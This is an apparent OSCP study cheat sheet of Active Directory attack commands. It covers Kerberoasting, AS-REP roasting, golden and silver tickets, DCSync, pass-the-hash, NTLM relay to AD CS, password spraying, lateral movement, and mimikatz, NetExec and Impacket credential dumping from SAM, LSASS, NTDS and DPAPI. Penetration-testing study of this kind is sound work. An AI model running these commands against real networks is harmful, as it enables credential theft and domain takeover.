---
title: Active Directory commands
description: Commands preserved from the original reference. Replace angle-bracket
  placeholders before running; check your installed tool’s help for version-specific
  options.
tags:
  - oscp
  - reference
---

# Active Directory commands

[[README#Practice exam workflow|Practice methodology]] · [[OSCP/Reference/00-Reference-Index|Reference index]]

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options.

## Active Directory

### Manual enumeration

```powershell
net user /domain                                                               # list domain users
net group /domain                                                              # list domain groups
net group "<GROUP>" /domain                                                    # list domain group members
Get-NetDomain                                                                  # show current AD domain
Get-NetUser | select cn,pwdlastset,lastlogon                                   # list users with password and logon fields
Get-NetGroup | select cn                                                       # list domain groups
Get-NetGroup "<GROUP>" | select member                                         # list group members
Get-NetComputer | select dnshostname,operatingsystem,operatingsystemversion    # list domain computers
Find-LocalAdminAccess                                                          # find machines where current user is local admin
Get-NetSession -ComputerName <RHOST>                                           # list sessions on remote host
Convert-SidToName S-1-5-21-...                                                 # resolve SID to name
```

### Object permission enumeration

| Permission             | Description                |
|------------------------|----------------------------|
| GenericAll             | Full permissions on object |
| GenericWrite           | Edit certain attributes    |
| WriteOwner             | Change ownership           |
| WriteDACL              | Edit ACEs                  |
| AllExtendedRights      | Change/reset password      |
| ForceChangePassword    | Password change            |
| Self (Self-Membership) | Add self to group          |

```powershell
Get-ObjectAcl -Identity <USERNAME>                                                                                                     # enumerate object ACLs
Get-ObjectAcl -Identity "<GROUP>" | ? {$_.ActiveDirectoryRights -eq "GenericAll"} | select SecurityIdentifier,ActiveDirectoryRights    # find GenericAll rights
```

### AS-REP roasting

```bash
impacket-GetNPUsers <DOMAIN>/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast         # unauthenticated AS-REP roast users
impacket-GetNPUsers <DOMAIN>/<USERNAME>:<PASSWORD> -request -format hashcat -outputfile hashes.asreproast    # authenticated AS-REP roast
.\Rubeus.exe asreproast /nowrap                                                                              # AS-REP roast from Windows
hashcat -m 18200 hashes.asreproast /PATH/TO/WORDLIST -r /usr/share/hashcat/rules/best64.rule                 # crack AS-REP hashes
```

### Kerberoasting

```bash
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <RHOST> -request                                                # request Kerberoast tickets
faketime 'now + 8 hours' impacket-GetUserSPNs -dc-ip <RHOST> -request <DOMAIN>/<USERNAME>:<PASSWORD> -k -dc-host <FQDN>    # Kerberoast with time skew
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast                                                                         # Kerberoast from Windows
hashcat -m 13100 hashes.kerberoast /PATH/TO/WORDLIST -r /usr/share/hashcat/rules/best64.rule                               # crack Kerberoast hashes
```

### Silver tickets

```bash
# Gather: NTLM of service account, Domain SID, Target SPN
iwr -UseDefaultCredentials http://<RHOST>    # test default credentials to service
mimikatz                                     # sekurlsa::logonpasswords
whoami /user                                 # capture current user SID
mimikatz                                     # kerberos::golden /sid:<SID> /domain:<DOMAIN> /ptt /target:<RHOST> /service:http /rc4:<NTLM> /user:<USERNAME>
klist                                        # confirm injected silver ticket
```

### Golden tickets

```bash
mimikatz                      # lsadump::lsa /patch                    # get krbtgt hash
mimikatz                      # kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<SID> /krbtgt:<HASH> /ptt
.\PsExec.exe \\<RHOST> cmd    # use hostname, not IP
```

### DCSync

```bash
mimikatz                                                                                     # lsadump::dcsync /user:<DOMAIN>\Administrator          # DCSync Administrator with Mimikatz
impacket-secretsdump -just-dc-user Administrator <DOMAIN>/<USERNAME>:"<PASSWORD>"@<RHOST>    # DCSync one user with Impacket
```

### Pass the hash

```bash
impacket-wmiexec -hashes :<NTLM_HASH> Administrator@<RHOST>                                   # pass-the-hash with WMIExec
impacket-psexec <DOMAIN>/administrator@<RHOST> -hashes <LM_HASH>:<NTLM_HASH>                  # pass-the-hash with PsExec
xfreerdp /v:<RHOST> /u:<USERNAME> /d:<DOMAIN> /pth:'<HASH>' /dynamic-resolution +clipboard    # pass-the-hash with RDP
```

### Overpass the hash (pass-the-key)

Turn an NTLM hash into a Kerberos TGT, then authenticate with the ticket — useful when a host blocks NTLM but allows Kerberos.

```bash
impacket-getTGT <DOMAIN>/<USERNAME> -hashes :<NTLM_HASH>      # request a TGT using the NT hash
export KRB5CCNAME=<USERNAME>.ccache                           # point tools at the ticket cache
impacket-psexec <DOMAIN>/<USERNAME>@<RHOST> -k -no-pass       # authenticate with the ticket (Kerberos)
```

### Lateral movement

```powershell
# WMI
wmic /node:<RHOST> /user:<USERNAME> /password:<PASSWORD> process call create "cmd"    # create remote process with WMI

# WinRS
winrs -r:<RHOST> -u:<USERNAME> -p:<PASSWORD> "cmd /c hostname & whoami"              # execute remote command with WinRS
winrs -r:<RHOST> -u:<USERNAME> -p:<PASSWORD> "powershell -nop -w hidden -e <B64>"    # launch encoded remote PowerShell

# PSExec
.\PsExec64.exe -i \\<RHOST> -u <DOMAIN>\<USERNAME> -p <PASSWORD> cmd    # interactive remote cmd with PsExec
```

PsExec flags worth knowing: `-c` copy the exe to the target (`-f` to overwrite), `-s` run as SYSTEM, `-h` run elevated, `-i` interactive, `@targets.txt` run across many hosts.

```powershell
# WinRM from PowerShell (needs admin + reachable 5985/5986)
Test-WSMan -ComputerName <RHOST>                                                             # confirm WinRM is listening
Test-NetConnection -ComputerName <RHOST> -CommonTCPPort WINRM                                # confirm the port is open
$cred = Get-Credential                                                                       # prompt for creds
Invoke-Command -ComputerName <RHOST> -Credential $cred -ScriptBlock { whoami; hostname }     # run commands remotely
# Inline credential (no prompt)
$cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', (ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force))

# SMB sessions (net use) — SSO, explicit creds, or mount a share
net use \\<RHOST>                                              # authenticate with current (SSO) context
net use \\<RHOST> /u:<DOMAIN>\<USERNAME> <PASSWORD>           # authenticate with explicit creds
net use * \\<RHOST>\<SHARE> /u:<USERNAME> <PASSWORD>         # mount share to next free drive letter

# Service control (sc) over an established SMB session — convert a command into a service
sc \\<RHOST> query state= all                                 # list all services (find the SERVICE_NAME, not display name)
sc \\<RHOST> qc <SERVICE>                                     # show a service's binpath/config
sc \\<RHOST> config <SERVICE> start= demand                   # enable a disabled service before starting
sc \\<RHOST> start <SERVICE>                                  # start it
```

### Kerberos ticket reuse

With administrator rights on a host, tickets already in memory can be reused — no password or hash needed.

```bash
.\Rubeus.exe dump /nowrap        # extract TGTs/STs from other logon sessions
.\Rubeus.exe ptt /ticket:<KIRBI_OR_BASE64>    # inject a ticket into the current session, then act as that identity
```

### Skeleton key (lab only — never in production)

In-memory DC patch (`mimikatz misc::skeleton`) that adds a universal backdoor password (`mimikatz`) alongside each account's real password. RC4 only, non-persistent (gone on reboot), and must be applied to every DC. Remediation is a DC reboot. Destructive and detectable — note it as a concept; do not run it on a real engagement.

### Volume shadow copy (NTDS.dit)

```bash
vshadow.exe -nw -p C:                                                                         # create C: volume shadow copy
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\windows\ntds\ntds.dit C:\ntds.dit.bak    # copy ntds.dit from shadow copy
reg.exe save hklm\system C:\system.bak                                                        # save SYSTEM hive
impacket-secretsdump -ntds ntds.dit.bak -system system.bak LOCAL                              # dump domain hashes offline
```

## AD CS (Active Directory Certificate Services)

```bash
certipy find -username <USERNAME>@<DOMAIN> -password <PASSWORD> -dc-ip <RHOST> -vulnerable -stdout    # enumerate vulnerable AD CS templates
```

| ESC   | Technique                                    |
|-------|----------------------------------------------|
| ESC1  | Misconfigured template — enroll with alt UPN |
| ESC2  | Any Purpose EKU abuse                        |
| ESC3  | Enrollment agent template                    |
| ESC4  | Writable template ACL                        |
| ESC6  | EDITF_ATTRIBUTESUBJECTALTNAME2 on CA         |
| ESC7  | Vulnerable CA ACL                            |
| ESC8  | NTLM relay to AD CS HTTP                     |
| ESC9  | No security extensions                       |
| ESC10 | Weak certificate mappings                    |

```bash
# ESC1
certipy req -ca '<CA>' -username <USERNAME>@<DOMAIN> -password <PASSWORD> -target <CA> -template <TEMPLATE> -upn administrator@<DOMAIN>    # request cert with alternate UPN
certipy auth -pfx administrator.pfx -dc-ip <RHOST>                                                                                         # authenticate with issued certificate

# ESC8 - NTLM Relay
certipy relay -target 'http://<CA>'                         # relay NTLM to AD CS HTTP endpoint
python3 PetitPotam.py <RHOST> <DOMAIN>                      # coerce machine authentication
certipy auth -pfx dc.pfx -dc-ip <RHOST>                     # authenticate as machine with PFX
export KRB5CCNAME=dc.ccache                                 # use machine Kerberos cache
impacket-secretsdump -k -no-pass <DOMAIN>/'dc$'@<DOMAIN>    # dump secrets with machine ticket

# CSR / certificate handling
openssl req -new -newkey rsa:2048 -nodes -keyout <CERT>.key -out <CERT>.csr -subj "/CN=<FQDN>" -addext "subjectAltName=DNS:<FQDN>"    # generate key and CSR with SAN
certreq -submit -config "<CA_HOST>\<CA_NAME>" -attrib "CertificateTemplate:<TEMPLATE>" <CERT>.csr <CERT>.cer                          # submit CSR to AD CS
openssl pkcs12 -export -inkey <CERT>.key -in <CERT>.cer -out <CERT>.pfx                                                               # bundle cert and key as PFX
openssl pkcs12 -in <CERT>.pfx -out <CERT>.crt -clcerts -nokeys -passin pass:'<PASSWORD>'                                              # extract certificate from PFX
openssl pkcs12 -in <CERT>.pfx -out <CERT>.key -nocerts -nodes -passin pass:'<PASSWORD>'                                               # extract private key from PFX
```

## BloodHound

```bash
# Setup
sudo neo4j console    # start Neo4j database
bloodhound            # launch BloodHound GUI

# Collection
bloodhound-python -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -gc '<DOMAIN>' -ns <RHOST> -c all --zip                            # collect BloodHound data with password
KRB5CCNAME=user.name.ccache faketime 'now + 8 hours' bloodhound-python -k -u user.name -d FQDN -c All -ns <IP> --disable-autogc    # collect with Kerberos ticket

# Kerberos time skew
faketime 'now + 8 hours' bloodhound-python -u <USERNAME> -p <PASSWORD> -d <DOMAIN> -dc <DOMAIN> -c all --disable-autogc    # collect while offsetting clock
```

BloodHound uses Neo4j and graph theory to map group memberships, nested groups, sessions, and ACLs into attack paths.

**Ingestors:** `SharpHound` (official C#/PowerShell, run on a domain host), `bloodhound-python` (above), `rusthound` (Rust). Common `-c` collection methods:

| Method         | Collects                                              |
|----------------|-------------------------------------------------------|
| `Default`      | Group membership, sessions, trusts, ACLs, local admin |
| `All`          | Everything except `GPOLocalGroup`                     |
| `DCOnly`       | LDAP-only, no host touch (stealthy)                   |
| `ComputerOnly` | Sessions + local-group data from hosts                |

**Workflow:** after import, tag compromised accounts as **Owned Principals** and objectives (Domain Admins, DB/file servers) as **High Value Targets**, then run built-in queries such as *Find Shortest Paths to Domain Admins*, *Shortest Paths from Owned Principals*, and *Find Principals with DCSync Rights*.

## NetExec

Reference: https://gist.github.com/strikoder/99635df00444bbf5fc90ca83ec8051a0

```bash
# Install / help
pipx install netexec                                   # install NetExec in pipx
sudo apt install netexec                               # install NetExec from distro packages
nxc <PROTOCOL> <TARGET> -u <USER> -p <PASS> [FLAGS]    # basic syntax
nxc <PROTOCOL> -L                                      # list modules for protocol
nxc <PROTOCOL> -M <MODULE> --options                   # show module options

# Targets / global options
nxc smb <RHOST>                                                      # single target
nxc smb <CIDR>                                                       # CIDR range
nxc smb targets.txt                                                  # target file
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --verbose            # verbose output
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --log output.log     # log output
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dns-server <IP>    # use custom DNS server

# Password spraying / auth controls
nxc smb targets.txt -u users.txt -p passwords.txt -d <DOMAIN> --continue-on-success    # domain spray and keep going
nxc smb targets.txt -u users.txt -p '<PASSWORD>' -d <DOMAIN> --continue-on-success     # single-password spray
nxc smb targets.txt -u users.txt -p passwords.txt --local-auth                         # local account spray
nxc smb targets.txt -u users.txt -p passwords.txt --no-bruteforce                      # stop after first valid per target
nxc smb targets.txt -u users.txt -p passwords.txt --jitter 5                           # add delay jitter
nxc smb targets.txt -u users.txt -p passwords.txt --gfail-limit 10                     # global fail limit
nxc smb targets.txt -u users.txt -p passwords.txt --ufail-limit 3                      # per-user fail limit
nxc smb targets.txt -u users.txt -p passwords.txt --fail-limit 5                       # per-host fail limit

# Authentication methods
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>                                                                   # domain password auth
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth                                                                  # local password auth
nxc smb <RHOST> -u '<USERNAME>' -H '<NTLM_HASH>'                                                                              # pass-the-hash
nxc smb <RHOST> -u '<USERNAME>' -H '<LM_HASH>:<NTLM_HASH>'                                                                    # pass LM:NTLM hash pair
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -k                                                                # Kerberos with password
nxc smb <RHOST> -u '<USERNAME>' --use-kcache -k                                                                               # Kerberos from ccache
nxc smb <RHOST> -u '<USERNAME>' --aesKey <AES_KEY> -k                                                                         # Kerberos with AES key
nxc smb <RHOST> --pfx-cert cert.pfx --pfx-pass '<PASSWORD>'                                                                   # certificate auth with PFX
nxc smb <RHOST> --pem-cert cert.pem --pem-key key.pem                                                                         # certificate auth with PEM
faketime 'now + <HOURS> hours' netexec smb <RHOST> -u '<MACHINE_ACCOUNT>$' -p '<PASSWORD>' -k --generate-tgt <CCACHE_NAME>    # generate TGT while offsetting local time
faketime 'now + <HOURS> hours' netexec smb <RHOST> -u '<HOSTNAME>$' -p '<HOST_PASSWORD>' -k --generate-tgt <HOSTNAME>         # generate host machine-account TGT while offsetting local time

# SMB enumeration
nxc smb <CIDR>                                                                          # check SMB version/signing
nxc smb <CIDR> --gen-relay-list relay.txt                                               # find SMB relay targets
nxc smb <RHOST> -u '' -p '' --pass-pol                                                  # password policy
nxc smb <RHOST> -u '' -p '' --shares                                                    # anonymous shares
nxc smb <RHOST> -u 'guest' -p '' --rid-brute | grep 'SidTypeUser' | awk '{print $6}'    # RID brute valid users
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares --filter-shares read,write     # readable/writable shares
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dir "C$"                              # list directory contents
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users                                 # enumerate users
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users --enabled                       # enabled users
# NetExec moved group enumeration from smb to ldap; use ldap --groups below.
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --computers                             # enumerate computers
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-groups                          # enumerate local groups
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --smb-sessions                          # active SMB sessions
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --loggedon-users                        # logged-on users
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --disks                                 # enumerate disks
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --interfaces                            # enumerate network interfaces
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --qwinsta                               # RDP sessions
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --tasklist                              # running processes

# SMB spider / files / execution
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --spider C$ --spider-folder Users --pattern password       # search share names
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --spider C$ --regex ".*\\.txt$" --content                  # regex and content search
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus -o DOWNLOAD_FLAG=true                       # recursive SMB spidering and download discovered files
nxc smb <RHOST> -d <DOMAIN> -u '<USERNAME>' -H '<NTLM_HASH>' -M spider_plus -o DOWNLOAD_FLAG=true OUTPUT_FOLDER=. MAX_FILE_SIZE=<BYTES>    # spider/download SMB files with pass-the-hash; raise max file size for large downloads
# Use faketime when local clock skew breaks auth; DOWNLOAD_FLAG saves discovered files and OUTPUT_FOLDER=. writes them under the current directory.
faketime 'now + <HOURS> hours' netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus -o DOWNLOAD_FLAG=true OUTPUT_FOLDER=.    # recursive SMB spidering with downloads
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file "\\Windows\\Temp\\file.txt" ./file.txt          # download file
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file ./payload.exe "\\Windows\\Temp\\payload.exe"    # upload file
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x "whoami"                                                # execute cmd.exe command
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -X '$PSVersionTable'                                       # execute PowerShell command
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --exec-method wmiexec -x "whoami"                          # choose exec method
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --wmi "SELECT * FROM Win32_Process"                        # WMI query over SMB

# SMB credential dumping / modules
nxc smb <DC_FQDN> -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' -k --generate-tgt <USERNAME> # 
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sam                          # dump SAM hashes
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --lsa                          # dump LSA secrets
nxc smb <DC> -u '<USERNAME>' -p '<PASSWORD>' --ntds                            # dump NTDS from DC
nxc smb <DC> -u '<USERNAME>' -p '<PASSWORD>' --ntds --enabled                  # dump enabled domain accounts only
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dpapi cookies                # dump DPAPI secrets/cookies
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sccm wmi                     # dump SCCM data via WMI
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy                      # dump LSASS with lsassy
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M nanodump                    # dump LSASS with nanodump
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus                 # recursive share spidering
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password                # find GPP passwords
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av                     # enumerate AV products
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_ca                     # enumerate AD CS CAs
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M spooler                     # check print spooler
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M webdav                      # check WebClient/WebDAV
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M rdp -o ACTION=enable        # enable RDP
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M wdigest -o ACTION=enable    # enable WDigest
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M keepass_discover            # find KeePass artifacts
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M winscp                      # dump WinSCP creds
nxc smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M wifi                        # dump WiFi creds

# LDAP
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --users                                 # enumerate AD users
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --groups                                # enumerate AD groups
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --computers                             # enumerate computers
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --dc-list                               # list domain controllers
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --get-sid                               # get domain SID
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --active-users                                      # active AD users
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --admin-count                                       # adminCount=1 users
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation                            # delegation targets
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --password-not-required                             # accounts with PASSWD_NOTREQD
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation                                   # delegation relationships
faketime 'now + <HOURS> hours' netexec ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation    # delegation relationships with local clock offset
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --gmsa                                              # enumerate gMSA accounts
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --query "(objectClass=user)" "cn,sAMAccountName"    # custom query
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --kerberoasting hashes.kerberoasting                # collect Kerberoast hashes
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --asreproast hashes.asreproast                      # collect AS-REP roast hashes
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' --dns-server <IP> --bloodhound -c All               # collect BloodHound data
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M adcs                                             # find AD CS/PKI
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M laps                                             # dump LAPS passwords if allowed
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M ldap-checker                                     # check LDAP signing/channel binding
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M maq                                              # MachineAccountQuota
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M enum_trusts                                      # enumerate trusts
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -M user-desc                                        # inspect user descriptions
nxc ldap <DC_FQDN> -k --kdcHost <DC_FQDN> -M daclread -o TARGET=<TARGET_OBJECT> ACTION=read       # read all ACEs on a target object with Kerberos
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -M daclread -o TARGET=<TARGET_OBJECT> ACTION=read                  # read all ACEs on target object
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -M daclread -o TARGET=<TARGET_OBJECT> ACTION=read PRINCIPAL=<USER>    # read rights a principal has on target
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -M daclread -o TARGET_DN="DC=<DOMAIN>,DC=<TLD>" ACTION=read RIGHTS=DCSync    # find principals with DCSync rights
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -M daclread -o TARGET=<TARGET_OBJECT> ACTION=read ACE_TYPE=denied    # read denied ACEs on target
nxc ldap <DC> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -M daclread -o TARGET=targets.txt ACTION=backup                     # backup DACLs for target list

# WinRM / WMI / RDP
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>                          # test WinRM credentials
nxc winrm <RHOST> -u '<USERNAME>' -H '<NTLM_HASH>'                                     # WinRM pass-the-hash
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth                         # WinRM local auth
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --port 5985 5986                     # check HTTP/HTTPS ports
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x "whoami"                          # execute cmd over WinRM
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -X '$PSVersionTable'                 # execute PowerShell over WinRM
nxc winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sam                                # dump SAM over WinRM
nxc wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --wmi "SELECT * FROM Win32_Service"    # WMI query
nxc wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x "whoami"                            # execute through WMI
nxc rdp <RHOST> -u '<USERNAME>' -p '<PASSWORD>'                                        # check RDP auth
nxc rdp <RHOST> -u '<USERNAME>' -H '<NTLM_HASH>'                                       # check RDP pass-the-hash
nxc rdp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --screenshot --screentime 10           # RDP screenshot

# MSSQL
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth             # MSSQL local auth
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>              # MSSQL domain auth
nxc mssql <RHOST> -u '<USERNAME>' -H '<NTLM_HASH>'                         # MSSQL pass-the-hash
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -q "SELECT @@version"    # run query
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x "whoami"              # run xp_cmdshell command
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_logins           # enumerate SQL logins
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_links            # enumerate linked servers
nxc mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M mssql_priv            # enumerate/exploit SQL privileges

# SSH / FTP / VNC / NFS
nxc ssh <RHOSTS> -u userfile -p passwordfile --no-bruteforce                           # test user/password pairs over SSH
nxc ssh <RHOST> -u '<USERNAME>' --key-file id_rsa                                      # SSH key auth
nxc ssh <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sudo-check                           # check sudo rights
nxc ssh <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file /etc/passwd ./passwd.txt    # SSH download
nxc ftp <RHOST> -u anonymous -p '' --ls                                                # FTP anonymous listing
nxc ftp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get file.txt                         # FTP download
nxc vnc <RHOST> -u '<USERNAME>' -p passwords.txt                                       # VNC password test
nxc vnc <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --screenshot                           # VNC screenshot
nxc nfs <RHOST> --shares                                                               # enumerate NFS shares
nxc nfs <RHOST> --share /export --ls                                                   # list NFS share
nxc nfs <RHOST> --share /export --get-file remote.txt local.txt                        # download from NFS

# NetExec database
cmedb                 # open NetExec database console
(cmedb) export smb    # export SMB results from cmedb
```

## Evil-WinRM

```bash
evil-winrm -i <RHOST> -u <USERNAME> -p <PASSWORD>                                      # open WinRM shell with password
evil-winrm -i <RHOST> -c /PATH/TO/<CERT>.crt -k /PATH/TO/<KEY>.key -u <USERNAME> -S    # open WinRM shell with certificate
evil-winrm -i <RHOST> -r <REALM>                                                       # open WinRM shell using Kerberos realm
```

> [!warning] Evil-WinRM Kerberos pitfalls (`-r <REALM>`)
> - **IP triggers a reverse-DNS prompt.** Kerberos needs an FQDN; passing `-i <IP>` makes Evil-WinRM offer a reverse lookup. Avoid it: add `<IP> <host>.<domain>` to `/etc/hosts` and connect by FQDN (`-i <host>.<domain>`).
> - **`No Kerberos credentials available` / `gss_init_sec_context ... GSS_S_COMPLETE`** means the ccache is empty or expired. Recover with: `klist` (check for a TGT) → `kinit <USER>@<REALM>` (or the [[Access-and-Transfers#Inline krb5.conf without editing /etc/krb5.conf|inline-config trick]]) → `export KRB5CCNAME=<FILE>.ccache` → retry.

## Impacket reference

```bash
impacket-GetADUsers -all -dc-ip <RHOST> <DOMAIN>/                                                     # enumerate AD users
impacket-GetNPUsers <DOMAIN>/<USERNAME> -request -no-pass -dc-ip <RHOST>                              # AS-REP roast without password
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <RHOST> -request                           # Kerberoast SPNs
impacket-lookupsid <DOMAIN>/<USERNAME>:<PASSWORD>@<RHOST>                                             # enumerate SIDs and users
impacket-secretsdump <DOMAIN>/<USERNAME>@<RHOST>                                                      # dump remote secrets
impacket-secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL                                 # dump local hives offline
impacket-psexec <USERNAME>@<RHOST>                                                                    # execute shell with PsExec
impacket-wmiexec <DOMAIN>/<USERNAME>@<RHOST> -k -no-pass                                              # execute shell with Kerberos WMI
impacket-smbclient <DOMAIN>/<USERNAME>:<PASSWORD>@<RHOST>                                             # connect to SMB with Impacket
impacket-ntlmrelayx -t ldap://<RHOST> --no-wcf-server --escalate-user <USERNAME>                      # relay NTLM to LDAP and grant rights
impacket-findDelegation <DOMAIN>/<USERNAME> -hashes :<HASH>                                           # enumerate delegation with hash
impacket-getST <DOMAIN>/<USERNAME> -spn <USERNAME>/<RHOST> -hashes :<HASH> -impersonate <USERNAME>    # request delegated service ticket
impacket-getTGT <DOMAIN>/<USERNAME>:<PASSWORD>                                                        # request TGT with password

export KRB5CCNAME=<USERNAME>.ccache                        # select Kerberos ccache
impacket-psexec <DOMAIN>/<USERNAME>@<RHOST> -k -no-pass    # PsExec using Kerberos ticket
```

## bloodyAD

```bash
# GET
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get writable                                      # list objects and attributes the current user can modify
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get children 'DC=<DOMAIN>,DC=<TLD>' --type user  # list domain user objects
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get object 'DC=<DOMAIN>,DC=<TLD>' --attr ms-DS-MachineAccountQuota  # read MachineAccountQuota
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get object '<ACCOUNTNAME>$' --attr ms-Mcs-AdmPwd  # read the LAPS password when permitted
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get membership '<USERNAME>'                  # inspect effective group membership
bloodyAD --host <RHOST> -d <DOMAIN> -u '<USERNAME>' -p '<PASSWORD>' get object '<SAM_ACCOUNT_NAME>'              # query a user object with LDAP credentials
